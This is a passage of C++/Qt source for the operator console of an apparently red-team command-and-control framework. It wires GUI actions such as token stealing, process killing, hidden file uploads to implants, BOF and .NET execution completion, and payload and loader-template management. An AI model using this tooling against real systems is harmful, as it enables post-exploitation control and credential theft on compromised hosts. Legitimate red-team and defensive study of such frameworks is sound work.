    // registered: the token task's output ("stolen <user> ... -> slot n")
    // renders beacon-style in this implant's console, exactly like typing
    // "token steal <pid>". The vaulted token then shows in `token list`.
    runCommandLine(QStringLiteral("token steal %1").arg(pid), target);
}

void MainWindow::quickActionKillProcess(qint64 pid, const QString &agentId)
{
    const QString target = agentId.isEmpty() ? m_selectedAgentId : agentId;
    if (target.isEmpty() || pid <= 0) {
        return;
    }
    if (target != m_selectedAgentId) {
        selectAgentRow(target);
    }
    // Destructive quick action (audit §6.1): a stale process snapshot
    // can target a recycled PID, so the confirmation names the exact
    // target and pid before dispatching.
    if (!confirmDestructive(
            this, QStringLiteral("Kill process"),
            QStringLiteral("Terminate PID %1 on implant %2? A stale process "
                           "list can name a recycled PID — check the tree "
                           "first.")
                .arg(pid)
                .arg(target))) {
        return;
    }
    // Back through the typed-command path so the dispatch is echoed and
    // registered: the killproc task's output renders beacon-style in this
    // implant's console, exactly like typing "killproc <pid>".
    runCommandLine(QStringLiteral("killproc %1").arg(pid), target);
}

// The Files tab asked for a listing: an enum_dir task on the implant that
// owns the tree the request came from ("" = its session cwd). Not
// console-dispatched — the browser renders the result; the console only
// gets the summary line.
void MainWindow::onFetchDir(const QString &agentId, const QString &path)
{
    if (qEnvironmentVariableIsSet("HALITE_TRACE_FETCH")) {
        fprintf(stderr, "TRACE onFetchDir path='%s' agent=%s\n",
                path.toUtf8().constData(),
                agentId.toUtf8().constData());
    }
    if (agentId.isEmpty()) {
        return;
    }
    QJsonObject args;
    if (!path.isEmpty()) {
        args.insert(QStringLiteral("path"), path);
    }
    m_api.createTask(agentId, QStringLiteral("enum_dir"), args);
}

// The Files tab's "Upload…" action: a small dialog picks the local file
// (and optionally marks it hidden on the implant / keeps an existing
// remote file intact). The upload itself dispatches through the command
// bar for the OWNING implant (audit §3.3: the signal's agent id, not
// whatever is selected when the dialog closes), so it echoes and renders
// like a typed `upload` (including its beacon-style result).
void MainWindow::onFilesUpload(const QString &remoteDir, const QString &agentId)
{
    const QString target = agentId.isEmpty() ? m_selectedAgentId : agentId;
    if (target.isEmpty()) {
        return;
    }
    QDialog dialog(this);
    frameDialog(&dialog, QStringLiteral("Upload file"));
    auto *layout = new QVBoxLayout(&dialog);

    auto *pathRow = new QHBoxLayout;
    auto *pathEdit = new QLineEdit;
    pathEdit->setObjectName(QStringLiteral("filesUploadPathEdit"));
    pathEdit->setPlaceholderText(QStringLiteral("Local file to upload..."));
    auto *browseButton = new QPushButton(QStringLiteral("Browse..."));
    pathRow->addWidget(pathEdit, 1);
    pathRow->addWidget(browseButton);
    auto *hiddenBox = new QCheckBox(QStringLiteral("Make hidden"));
    hiddenBox->setObjectName(QStringLiteral("filesUploadHiddenBox"));
    // Overwrite is the command-bar default, but a silent clobber of a
    // same-named remote file is exactly the accident the confirmation
    // policy exists for (audit §6.1): the checkbox makes the choice
    // explicit and --no-overwrite keeps the remote file intact.
    auto *overwriteBox = new QCheckBox(QStringLiteral("Overwrite if it exists"));
    overwriteBox->setObjectName(QStringLiteral("filesUploadOverwriteBox"));
    overwriteBox->setChecked(true);
    overwriteBox->setToolTip(QStringLiteral(
        "Unchecked: the upload fails on the implant when a file with the\n"
        "same remote name already exists (--no-overwrite)."));
    auto *targetLabel = new QLabel;
    // "Goes to:" preview — the file keeps its own name inside the shown
    // folder (an empty remoteDir = the implant's session cwd).
    auto targetFor = [remoteDir](const QString &local) {
        const QString name = QFileInfo(local).fileName();
        if (name.isEmpty()) {
            return QString();
        }
        QString target = remoteDir;
        if (!target.isEmpty() && !target.endsWith(QLatin1Char('\\')) &&
            !target.endsWith(QLatin1Char('/'))) {
            target += QLatin1Char('\\');
        }
        return target + name;
    };
    auto updateTarget = [pathEdit, targetLabel, targetFor]() {
        const QString target = targetFor(pathEdit->text());
        targetLabel->setText(target.isEmpty()
                                 ? QStringLiteral("Goes to: (a file name is "
                                                  "required)")
                                 : QStringLiteral("Goes to: %1").arg(target));
    };
    connect(pathEdit, &QLineEdit::textChanged, this, updateTarget);
    connect(browseButton, &QPushButton::clicked, this, [this, pathEdit]() {
        const QString picked = QFileDialog::getOpenFileName(
            this, QStringLiteral("Choose file to upload"));
        if (!picked.isEmpty()) {
            pathEdit->setText(picked);
        }
    });
    // Standard box: OK is the default action (the hand-rolled box left
    // it without one, so Enter did not accept), Cancel rejects. The
    // object name stays put — the demo harness clicks it by name.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
        QStringLiteral("filesUploadOkButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    layout->addLayout(pathRow);
    layout->addWidget(targetLabel);
    layout->addWidget(hiddenBox);
    layout->addWidget(overwriteBox);
    layout->addWidget(buttons);
    updateTarget();
    pathEdit->setFocus();

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }
    const QString local = pathEdit->text().trimmed();
    if (local.isEmpty()) {
        return;
    }
    const QFileInfo info(local);
    if (!info.exists() || !info.isFile()) {
        // Validation failures get the persistent record too (audit §6.9):
        // with an implant selected the general console is NOT on screen,
        // so the event-log row is the only lasting trace.
        appendConsole(QStringLiteral("not a file: %1").arg(local));
        recordClientEvent(QStringLiteral("upload"),
                          QStringLiteral("not a file: %1").arg(local),
                          /*bad=*/true);
        showStatusMessage(QStringLiteral("not a file: %1").arg(local),
                          kStatusErrorMs);
        return;
    }
    // --hidden marks the written file hidden on the implant
    // (WIRE_UPLOAD_HIDDEN); --no-overwrite keeps an existing remote file
    // intact. Both paths ride as quoted single tokens (the tokenizer
    // strips the quotes, \" and \\ escape), so spaces — and even quote
    // characters — in local names survive (audit §6.4).
    QString line = QStringLiteral("upload");
    if (hiddenBox->isChecked()) {
        line += QStringLiteral(" --hidden");
    }
    if (!overwriteBox->isChecked()) {
        line += QStringLiteral(" --no-overwrite");
    }
    line += QLatin1Char(' ') + quoteCommand(local) + QLatin1Char(' ') +
            quoteCommand(targetFor(local));
    runCommandLine(line, target);
}

// Recognises a task event as belonging to a command typed into the command
// bar. `consume` removes the entry (used once, when the result renders).
//
// CORRELATION (audit §2.2): the first pass matches the task's exact id
// against the entries the creation announcements stamped — that is what
// keeps two operators' identical commands (or a direct command and a
// TimeLoop body, identical after the loop tag is stripped) from
// consuming each other's entries. The second pass only considers
// UN-identified entries (the loose agent/type/args comparison) and
// stamps them with the task's id, so every later event for that task
// correlates exactly.
bool MainWindow::matchConsoleDispatch(const QJsonObject &task, bool consume)
{
    const QString agentId = task.value(QStringLiteral("agent_id")).toString();
    const QString type = task.value(QStringLiteral("type")).toString();
    QJsonObject args = task.value(QStringLiteral("args")).toObject();
    // TimeLoop iteration tasks carry the server's args.loop tag; dispatch
    // entries never do — strip it so iterations match the command that
    // started the loop.
    args.remove(QStringLiteral("loop"));
    const qint64 taskId = jsonId(task.value(QStringLiteral("id")));

    // Pass 1: exact task-id correlation.
    if (taskId != 0) {
        for (int i = 0; i < m_consoleDispatches.size(); ++i) {
            if (m_consoleDispatches.at(i).taskId == taskId) {
                if (consume) {
                    m_consoleDispatches.removeAt(i);
                }
                return true;
            }
        }
    }

    // Pass 2: un-identified entries only (see the header comment).
    for (int i = 0; i < m_consoleDispatches.size(); ++i) {
        ConsoleDispatch &dispatch = m_consoleDispatches[i];
        if (dispatch.taskId != 0) {
            continue; // already correlated with a different task
        }
        if (dispatch.agentId == agentId && dispatch.type == type &&
            dispatch.args == args) {
            if (taskId != 0) {
                dispatch.taskId = taskId; // stamp for exact matching
            }
            if (consume) {
                m_consoleDispatches.removeAt(i);
            }
            return true;
        }
    }
    return false;
}

bool MainWindow::eventFilter(QObject *watched, QEvent *event)
{
    // Both tab strips get the same drag/reorder/detach handling (audit
    // §6.8): identify which bar the event belongs to and route it with
    // the strip that owns it.
    QTabWidget *tabStrip = nullptr;
    if (watched == m_rightTabs->tabBar()) {
        tabStrip = m_rightTabs;
    } else if (watched == m_bottomTabs->tabBar()) {
        tabStrip = m_bottomTabs;
    }
    if (tabStrip && (event->type() == QEvent::MouseButtonPress
                     || event->type() == QEvent::MouseButtonRelease)) {
        handleTabMouse(static_cast<QMouseEvent *>(event), tabStrip);
        return false; // Qt handles native tab selection and reordering.
    }

    // Tab bar: right-click -> "Detach" menu item for that tab.
    if (tabStrip && event->type() == QEvent::ContextMenu) {
        auto *menuEvent = static_cast<QContextMenuEvent *>(event);
        const int index = tabStrip->tabBar()->tabAt(menuEvent->pos());
        if (index >= 0) {
            QMenu menu(this);
            auto *detachAction = menu.addAction(
                QStringLiteral("Detach \"%1\"").arg(tabStrip->tabText(index)));
            detachAction->setToolTip(
                QStringLiteral("Opens in its own window; closing that window "
                               "puts the pane back"));
            const bool bottom = tabStrip == m_bottomTabs;
            connect(detachAction, &QAction::triggered, this,
                    [this, index, bottom]() { detachTabAt(index, bottom); });
            menu.exec(menuEvent->globalPos());
        }
        return true;
    }

    // Floating pane windows: re-dock the pane before the window dies.
    if (event->type() == QEvent::Close) {
        auto *widget = qobject_cast<QWidget *>(watched);
        auto it = widget ? m_detachedPanes.find(widget) : m_detachedPanes.end();
        if (it != m_detachedPanes.end()) {
            auto reattach = it.value();
            m_detachedPanes.erase(it);
            // Drop the reverse index too: the window is about to be
            // destroyed, and closeDetachedWindowFor() must not hand back
            // a dangling pointer for it.
            for (auto own = m_detachedOwners.begin();
                 own != m_detachedOwners.end();) {
                if (own.value() == widget) {
                    own = m_detachedOwners.erase(own);
                } else {
                    ++own;
                }
            }
            reattach(); // re-parents the pane back; then WA_DeleteOnClose
            return false; // destroys the (now empty) window
        }
    }

    // Agents table: the Delete key does what the "Delete agent" button does,
    // confirmation box included. The table itself ignores Delete (its cells
    // are not editable), so nothing is consumed before we get here.
    if (watched == m_agentsTable->viewport() && event->type() == QEvent::KeyPress) {
        auto *key = static_cast<QKeyEvent *>(event);
        if (key->key() == Qt::Key_Delete) {
            deleteAgent();
            return true;
        }
    }

    if (watched == m_commandEdit && event->type() == QEvent::KeyPress) {
        auto *key = static_cast<QKeyEvent *>(event);
        if (key->key() == Qt::Key_Up && !m_commandHistory.isEmpty()) {
            if (m_historyPos < 0) {
                m_historyPos = 0; // fresh line -> newest entry
            } else if (m_historyPos + 1 < m_commandHistory.size()) {
                m_historyPos++; // walk toward older entries
            }
            m_commandEdit->setText(m_commandHistory.at(m_historyPos));
            m_commandEdit->setCursorPosition(m_commandEdit->text().length());
            return true;
        }
        if (key->key() == Qt::Key_Down && m_historyPos >= 0) {
            m_historyPos--;
            m_commandEdit->setText(m_historyPos >= 0
                                       ? m_commandHistory.at(m_historyPos)
                                       : QString());
            m_commandEdit->setCursorPosition(m_commandEdit->text().length());
            return true;
        }
        if (key->key() == Qt::Key_Tab) {
            const QString text = m_commandEdit->text();
            const int space = text.indexOf(QLatin1Char(' '));
            const QString prefix = space < 0 ? text : text.left(space);

            // "bof <TAB>": complete the FIRST argument - a stored BOF name
            // from the cached list (refreshed on connect, after uploads /
            // deletes and via the BOFs tab) - instead of the command word.
            // Only the first argument completes; later tokens are the BOF's
            // own args, which have no enumerable source. Numeric ids are
            // visible in the BOFs tab and rarely share a prefix with names.
            const int cur = m_commandEdit->cursorPosition();
            int argStart = cur;
            while (argStart > 0 && text.at(argStart - 1) != QLatin1Char(' ')) {
                argStart--;
            }
            const QString firstWord =
                (space < 0 ? text : text.left(space)).toLower();
            if (firstWord == QLatin1String("bof") && space >= 0 &&
                argStart == space + 1) {
                const QString token = text.mid(argStart, cur - argStart);
                // Completion candidates are QUOTED when they carry spaces
                // (audit §6.4): an unquoted "my object" parses as the
                // name "my" plus a stray argument "object". The parser's
                // tokenizer strips the quotes back off.
                auto quoted = [](const QString &name) {
                    return name.contains(QLatin1Char(' '))
                               ? QStringLiteral("\"%1\"").arg(name)
                               : name;
                };
                QStringList matches;
                for (const QJsonValue &value : m_bofs) {
                    const QString name = value.toObject()
                                             .value(QStringLiteral("name"))
                                             .toString();
                    if (name.startsWith(token, Qt::CaseInsensitive)) {
                        matches.append(name);
                    }
                }
                matches.sort();
                const QString suffix = text.mid(cur);
                if (matches.size() == 1) {
                    // Unique candidate: fill it in, and prompt for the
                    // BOF's args with a trailing space when the line ends
                    // at the name.
                    QString replacement = quoted(matches.first());
                    if (suffix.isEmpty()) {
                        replacement += QLatin1Char(' ');
                    }
                    m_commandEdit->setText(text.left(argStart) + replacement +
                                           suffix);
                    m_commandEdit->setCursorPosition(
                        argStart + replacement.size());
                } else if (!matches.isEmpty()) {
                    // Several candidates: extend to the longest common
                    // prefix (when that helps), then list the options.
                    const QString common = quoted(longestCommonPrefix(matches));
                    if (common.size() > token.size()) {
                        QString replacement = common;
                        if (suffix.isEmpty()) {
                            replacement += QLatin1Char(' ');
                        }
                        m_commandEdit->setText(text.left(argStart) +
                                               replacement + suffix);
                        m_commandEdit->setCursorPosition(
                            argStart + replacement.size());
                    }
                    appendAgentLog(selectedAgentId(),
                                   QStringLiteral("bofs: %1")
                                       .arg(matches.join(", ")));
                }
                return true;
            }

            // "dotnet <TAB>": the same first/second-argument completion
            // as bof, one token further along - argument 1 is the mode
            // (inline | subproc), argument 2 a version-qualified stored
            // file name from the cached Dotnet list. Later tokens are the
            // file's own args, which have no enumerable source.
            if (firstWord == QLatin1String("dotnet") && space >= 0) {
                const QString between = text.mid(space + 1, argStart - space - 1);
                const QString betweenTrimmed = between.trimmed();
                const int argIndex = betweenTrimmed.isEmpty() ? 1 : 2;
                if (argIndex <= 2 && !betweenTrimmed.contains(QLatin1Char(' '))) {
                    const QString token = text.mid(argStart, cur - argStart);
                    QStringList matches;
                    if (argIndex == 1) {
                        static const char *const kDotnetModes[] = {"inline", "subproc"};
                        for (const char *mode : kDotnetModes) {
                            const QString candidate = QString::fromLatin1(mode);
                            if (candidate.startsWith(token, Qt::CaseInsensitive)) {
                                matches.append(candidate);
                            }
                        }
                    } else {
                        for (const QJsonValue &value : m_dotnets) {
                            const QJsonObject dotnet = value.toObject();
                            QString candidate = dotnet.value(QStringLiteral("name"))
                                                  .toString();
                            const QString version =
                                dotnet.value(QStringLiteral("dotnet_version")).toString();
                            if (!version.isEmpty()) {
                                candidate += QLatin1Char('@') + version;
                            }
                            if (candidate.startsWith(token, Qt::CaseInsensitive)) {
                                matches.append(candidate);
                            }
                        }
                    }
                    matches.sort();
                    const QString suffix = text.mid(cur);
                    // Quoted when the candidate carries spaces (audit
                    // §6.4 — same rule as the bof completion above).
                    auto quoted = [](const QString &name) {
                        return name.contains(QLatin1Char(' '))
                                   ? QStringLiteral("\"%1\"").arg(name)
                                   : name;
                    };
                    if (matches.size() == 1) {
                        // Unique candidate: fill it in, and prompt for the
                        // next token with a trailing space when the line
                        // ends at it.
                        QString replacement = quoted(matches.first());
                        if (suffix.isEmpty()) {
                            replacement += QLatin1Char(' ');
                        }
                        m_commandEdit->setText(text.left(argStart) + replacement +
                                               suffix);
                        m_commandEdit->setCursorPosition(
                            argStart + replacement.size());
                    } else if (!matches.isEmpty()) {
                        // Several candidates: extend to the longest common
                        // prefix (when that helps), then list the options.
                        const QString common =
                            quoted(longestCommonPrefix(matches));
                        if (common.size() > token.size()) {
                            QString replacement = common;
                            if (suffix.isEmpty()) {
                                replacement += QLatin1Char(' ');
                            }
                            m_commandEdit->setText(text.left(argStart) +
                                                   replacement + suffix);
                            m_commandEdit->setCursorPosition(
                                argStart + replacement.size());
                        }
                        appendAgentLog(
                            selectedAgentId(),
                            QStringLiteral("dotnet %1: %2")
                                .arg(argIndex == 1 ? QStringLiteral("modes")
                                                   : QStringLiteral("files"),
                                     matches.join(", ")));
                    }
                    return true;
                }
            }

            if (!prefix.isEmpty()) {
                QStringList matches;
                for (const auto &spec : commandSpecs) {
                    const QString name = QString::fromLatin1(spec.name);
                    // Sub-command rows share the parent's name; keep
                    // the option list duplicate-free.
                    if (name.startsWith(prefix, Qt::CaseInsensitive) &&
                        !matches.contains(name)) {
                        matches.append(name);
                    }
                }
                if (matches.size() == 1) {
                    m_commandEdit->setText(
                        matches.first() + (space < 0 ? QLatin1String(" ")
                                                     : text.mid(space)));
                    m_commandEdit->setCursorPosition(m_commandEdit->text().length());
                } else if (!matches.isEmpty()) {
                    // Complete the longest common prefix, then list options.
                    const QString common = longestCommonPrefix(matches);
                    if (common.size() > prefix.size()) {
                        m_commandEdit->setText(
                            common + (space < 0 ? QLatin1String(" ")
                                                : text.mid(space)));
                        m_commandEdit->setCursorPosition(m_commandEdit->text().length());
                    }
                    appendAgentLog(selectedAgentId(),
                                   QStringLiteral("commands: %1")
                                       .arg(matches.join(", ")));
                }
            }
            return true;
        }
        if (key->key() == Qt::Key_Escape) {
            m_commandEdit->clear();
            return true;
        }
    }
    return QMainWindow::eventFilter(watched, event);
}

void MainWindow::populateTasksTable(const QJsonArray &tasks)
{
    m_tasksTable->setRowCount(static_cast<int>(tasks.size()));
    int row = 0;
    for (const QJsonValue &value : tasks) {
        const QJsonObject task = value.toObject();
        const qint64 id = jsonId(task.value(QStringLiteral("id")));

        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        m_tasksTable->setItem(row, 0, idItem);
        m_tasksTable->setItem(row, 1,
                              new QTableWidgetItem(task.value(QStringLiteral("type")).toString()));
        m_tasksTable->setItem(row, 2,
                              new QTableWidgetItem(task.value(QStringLiteral("status")).toString()));
        m_tasksTable->setItem(row, 3,
                              new QTableWidgetItem(task.value(QStringLiteral("created_at")).toString()));
        m_tasksTable->setItem(row, 4,
                              new QTableWidgetItem(task.value(QStringLiteral("completed_at")).toString()));
        row++;
    }
    // The rows are new: the row-change tracker must not skip the
    // re-selection's detail fetch (audit §7.4).
    m_lastRows.insert(m_tasksTable, -1);
}

void MainWindow::onTaskRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    // A click that only moved the COLUMN within the same row is not a
    // new selection: the old code re-fetched the task's detail (and
    // re-rendered it) on every cell click (audit §7.4).
    if (m_lastRows.value(m_tasksTable, -1) == row) {
        return;
    }
    m_lastRows.insert(m_tasksTable, row);
    QTableWidgetItem *item = m_tasksTable->item(row, 0);
    if (!item) {
        return;
    }
    m_api.getTask(item->data(Qt::UserRole).toLongLong());
}

void MainWindow::showTaskResult(const QJsonObject &task, const QJsonValue &result,
                                bool fromConsole)
{
    // Results belong to the implant that produced them.
    const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();
    // The task's OWN status is the primary outcome (audit §2.3): a
    // missing/null exit code no longer defaults to success, and the
    // failed state is marked explicitly in every rendering path.
    const QString status = task.value(QStringLiteral("status")).toString();
    const bool failed = status == QLatin1String("failed");

    QString text;
    // TimeLoop iteration: attribute the output block to its iteration
    // ("[loop 3/12] shell whoami"), console view and Jobs view alike.
    QString loopHeader;
    if (loopIterationOf(task, &loopHeader)) {
        text += loopHeader + QLatin1Char('\n');
    }
    if (!fromConsole) {
        text += QStringLiteral("--- task %1 (%2) ---\n")
                    .arg(QString::number(jsonId(task.value(QStringLiteral("id")))))
                    .arg(task.value(QStringLiteral("type")).toString());
    }
    if (failed) {
        text += QStringLiteral("[task failed]\n");
    }
    if (!result.isObject()) {
        text += fromConsole
                    ? QStringLiteral("(no result)\n")
                    : QStringLiteral("status: %1 (no result yet)\n")
                          .arg(status.isEmpty() ? QStringLiteral("unknown")
                                                : status);
        appendAgentLogAt(taskAgent, resultStamp(task), text, kLogInfo);
        return;
    }

    const QJsonObject obj = result.toObject();
    const QString stdoutText = obj.value(QStringLiteral("stdout")).toString();
    const QString stderrText = obj.value(QStringLiteral("stderr")).toString();
    // Exit code: only a PRESENT numeric value counts (audit §2.3 — the
    // old code defaulted a missing/null exit code to 0, i.e. success).
    const QJsonValue exitValue = obj.value(QStringLiteral("exit_code"));
    const bool hasExitCode = exitValue.isDouble();
    const int exitCode = hasExitCode ? exitValue.toInt() : 0;

    // enum_dir results are structured data for the Files browser; the
    // console / Jobs view gets a one-line summary instead of the raw JSON.
    QString displayStdout = stdoutText;
    if (task.value(QStringLiteral("type")).toString() ==
        QLatin1String("enum_dir")) {
        const QJsonDocument listing =
            QJsonDocument::fromJson(stdoutText.toUtf8());
        if (listing.isObject()) {
            const QJsonObject doc = listing.object();
            displayStdout =
                QStringLiteral("enum_dir: %1 %2 at %3%4\n")
                    .arg(doc.value(QStringLiteral("entries")).toArray().size())
                    .arg(doc.value(QStringLiteral("entries")).toArray().size() == 1
                             ? QStringLiteral("entry")
                             : QStringLiteral("entries"))
                    .arg(doc.value(QStringLiteral("path")).toString())
                    .arg(doc.value(QStringLiteral("truncated")).toBool()
                             ? QStringLiteral(" (truncated)")
                             : QString());
        }
    }

    if (fromConsole) {
        // Beacon console: output lands raw, exactly as typed commands
        // would print it. Non-zero exits get a marker line.
        if (!displayStdout.isEmpty()) {
            text += displayStdout;
            if (!text.endsWith(QLatin1Char('\n'))) {
                text += QLatin1Char('\n');
            }
        }
        if (!stderrText.isEmpty()) {
            text += stderrText;
            if (!text.endsWith(QLatin1Char('\n'))) {
                text += QLatin1Char('\n');
            }
        }
        if (hasExitCode && exitCode != 0) {
            text += QStringLiteral("[exit code: %1]\n").arg(exitCode);
        }
        if (displayStdout.isEmpty() && stderrText.isEmpty() &&
            !(hasExitCode && exitCode != 0)) {
            // A failed task with no output still carries its
            // [task failed] marker; only a DONE task with nothing prints
            // the placeholder (audit §2.3).
            text += failed ? QString() : QStringLiteral("(no output)\n");
        }
    } else {
        // Jobs view: the task's status is the headline, not a hardcoded
        // "done" (audit §2.3).
        text += QStringLiteral("status: %1 | exit code: %2\n")
                    .arg(status.isEmpty() ? QStringLiteral("unknown") : status,
                         hasExitCode ? QString::number(exitCode)
                                     : QStringLiteral("(none)"));
        if (!displayStdout.isEmpty()) {
            text += QStringLiteral("stdout:\n%1\n").arg(displayStdout);
        }
        if (!stderrText.isEmpty()) {
            text += QStringLiteral("stderr:\n%1\n").arg(stderrText);
        }
    }

    const QString dataB64 = obj.value(QStringLiteral("data_b64")).toString();
    if (!dataB64.isEmpty()) {
        text += QStringLiteral("data_b64: %1 character(s)\n").arg(dataB64.size());
    }
    // The task's own completion time stamps the block (audit §6.6:
    // historical output stamped with "now" made multi-day audit output
    // ambiguous). The successful-`cd` working-directory update lives in
    // the task_complete handler (onWsEvent), not here: it must run for
    // EVERY completion — including one issued by another client, whose
    // result never reaches this rendering path (audit §3.2).
    appendAgentLogAt(taskAgent, resultStamp(task), text, kLogInfo);
}

// The display timestamp for a task result: the task's OWN completion
// time when the server carries one, in local time, with the date
// whenever the result is not from today. Empty/invalid falls back to the
// live "now" stamp (the live-console format).
QString MainWindow::resultStamp(const QJsonObject &task) const
{
    const QString completed =
        task.value(QStringLiteral("completed_at")).toString();
    if (completed.isEmpty()) {
        return QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    }
    const QDateTime when = QDateTime::fromString(completed, Qt::ISODate);
    if (!when.isValid()) {
        return QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    }
    const QDateTime local = when.toLocalTime();
    const QDateTime today = QDateTime::currentDateTime();
    return local.date() == today.date()
               ? local.toString(QStringLiteral("HH:mm:ss"))
               : local.toString(QStringLiteral("yyyy-MM-dd HH:mm:ss"));
}

// Downloads tab Save… gesture: ask for a local path (suggested from the
// download's filename) and stream the stored bytes into it. The row's
// recorded size/sha256 verify the transfer before the atomic commit
// (audit §5.3); the write result lands via ApiClient::fileSaved (console
// line + status message + event-log row).
void MainWindow::saveDownload(qint64 downloadId, const QString &suggestedName,
                              qint64 expectedSize,
                              const QString &expectedSha256)
{
    const QString path = QFileDialog::getSaveFileName(
        this, QStringLiteral("Save download"), suggestedName);
    if (path.isEmpty()) {
        return;
    }
    m_api.downloadFile(downloadId, path, expectedSize, expectedSha256);
}

// ------------------------------------------------------------------ payloads

void MainWindow::refreshPayloads()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listPayloads();
}

void MainWindow::onPayloadsReceived(const QJsonArray &payloads)
{
    m_payloads = payloads; // cached for the inject dialog's payload picker
    updateStatusCounts();
    populatePayloadsTable(payloads);
}

void MainWindow::populatePayloadsTable(const QJsonArray &payloads)
{
    // id -> name for the Listener column. The cached listener rows are the
    // only name source; the server nulls payloads.listener_id when their
    // listener is deleted, so a null here just means "unattributed" (or a
    // stale cache — the raw id is shown as the fallback).
    QHash<QString, QString> listenerNames;
    for (const QJsonValue &value : m_listeners) {
        const QJsonObject listener = value.toObject();
        listenerNames.insert(listener.value(QStringLiteral("id")).toString(),
                             listener.value(QStringLiteral("name")).toString());
    }

    m_payloadsTable->setRowCount(static_cast<int>(payloads.size()));
    int row = 0;
    for (const QJsonValue &value : payloads) {
        const QJsonObject payload = value.toObject();
        const qint64 id = jsonId(payload.value(QStringLiteral("id")));

        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        // The full record rides along so Download/Delete need no extra fetch.
        idItem->setData(Qt::UserRole + 1, QVariant::fromValue(payload));
        m_payloadsTable->setItem(row, 0, idItem);

        const QJsonValue listenerId = payload.value(QStringLiteral("listener_id"));
        const QString listenerIdStr =
            listenerId.isNull() || listenerId.isUndefined() ? QString() : listenerId.toString();
        const QString listenerText = listenerIdStr.isEmpty()
                                         ? QStringLiteral("-")
                                         : listenerNames.value(listenerIdStr, listenerIdStr);
        auto *listenerItem = new QTableWidgetItem(listenerText);
        if (!listenerIdStr.isEmpty() && !listenerNames.contains(listenerIdStr)) {
            // Listener gone from the cache: surface the endpoint snapshot so
            // the row still says where the implant calls back to.
            listenerItem->setToolTip(QStringLiteral("listener not in cache (%1:%2)")
                                         .arg(payload.value(QStringLiteral("host")).toString())
                                         .arg(QString::number(
                                             payload.value(QStringLiteral("port")).toDouble(),
                                             'f', 0)));
        }
        m_payloadsTable->setItem(row, 1, listenerItem);

        // agent_id stays null until an implant checks in with this payload.
        const QJsonValue agentId = payload.value(QStringLiteral("agent_id"));
        m_payloadsTable->setItem(row, 2,
                                 new QTableWidgetItem(agentId.isNull() || agentId.isUndefined()
                                                          ? QStringLiteral("-")
                                                          : agentId.toString()));
        m_payloadsTable->setItem(row, 3,
                                 new QTableWidgetItem(payload.value(QStringLiteral("artifact")).toString()));
        m_payloadsTable->setItem(row, 4,
                                 new QTableWidgetItem(payload.value(QStringLiteral("arch")).toString()));
        const QString payloadPipe = payload.value(QStringLiteral("pipe_path")).toString();
        m_payloadsTable->setItem(row, 5,
                                 new QTableWidgetItem(payloadPipe.isEmpty()
                                     ? payload.value(QStringLiteral("host")).toString()
                                     : payloadPipe));
        // kill_date is null unless the build asked for one.
        const QJsonValue killDate = payload.value(QStringLiteral("kill_date"));
        m_payloadsTable->setItem(row, 6,
                                 new QTableWidgetItem(killDate.isNull() || killDate.isUndefined()
                                                          ? QStringLiteral("-")
                                                          : killDate.toString()));
        m_payloadsTable->setItem(row, 7,
                                 new QTableWidgetItem(payload.value(QStringLiteral("status")).toString()));
        m_payloadsTable->setItem(
            row, 8,
            new QTableWidgetItem(QString::number(jsonId(payload.value(QStringLiteral("size"))))));
        m_payloadsTable->setItem(row, 9,
                                 new QTableWidgetItem(payload.value(QStringLiteral("created_at")).toString()));
        row++;
    }
    // The rows are new: the row-change tracker must not skip the
    // re-selection's console line (audit §7.4).
    m_lastRows.insert(m_payloadsTable, -1);
}

// ---------------------------------------------------------------- loaders
//
// Stored, editable loader templates (docs/protocol.md "Loaders"): Crinja/
// Jinja text rendered around a bin payload at download/hosting time. The
// list is metadata-only; the editor fetches the body with getLoader.

void MainWindow::refreshLoaders()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listLoaders();
    m_api.loaderVariables();
}

void MainWindow::onLoadersReceived(const QJsonArray &loaders)
{
    m_loaders = loaders;
    populateLoadersTable(loaders);
}

void MainWindow::onLoaderVariablesReceived(const QJsonArray &variables)
{
    m_loaderVariables = variables;
}

static QJsonObject loaderRecordAt(QTableWidget *table)
{
    if (!table || table->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = table->item(table->currentRow(), 0);
    return item ? item->data(Qt::UserRole + 1).toJsonObject() : QJsonObject();
}

void MainWindow::populateLoadersTable(const QJsonArray &loaders)
{
    m_loadersTable->setRowCount(static_cast<int>(loaders.size()));
    int row = 0;
    for (const QJsonValue &value : loaders) {
        const QJsonObject loader = value.toObject();
        const qint64 id = jsonId(loader.value(QStringLiteral("id")));
        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        idItem->setData(Qt::UserRole + 1, QVariant::fromValue(loader));
        m_loadersTable->setItem(row, 0, idItem);
        m_loadersTable->setItem(row, 1,
                                new QTableWidgetItem(loader.value(QStringLiteral("name")).toString()));
        m_loadersTable->setItem(row, 2,
                                new QTableWidgetItem(loader.value(QStringLiteral("kind")).toString()));
        m_loadersTable->setItem(row, 3,
                                new QTableWidgetItem(QString::number(jsonId(loader.value(QStringLiteral("size"))))));
        m_loadersTable->setItem(row, 4,
                                new QTableWidgetItem(loader.value(QStringLiteral("created_at")).toString()));
        m_loadersTable->setItem(row, 5,
                                new QTableWidgetItem(loader.value(QStringLiteral("updated_at")).toString()));
        row++;
    }
}

void MainWindow::addLoader()
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    LoaderEditorDialog dialog(m_loaderVariables, QString(), QString(), QString(), this);
    if (dialog.exec() == QDialog::Accepted) {
        m_api.createLoader(dialog.fields());
    }
}

void MainWindow::editLoader()
{
    const QJsonObject loader = loaderRecordAt(m_loadersTable);
    if (!requireSelection(statusMessageSink(), !loader.isEmpty(),
                          QStringLiteral("a loader template"))) {
        return;
    }
    // The list is metadata-only; the editor opens when the body arrives.
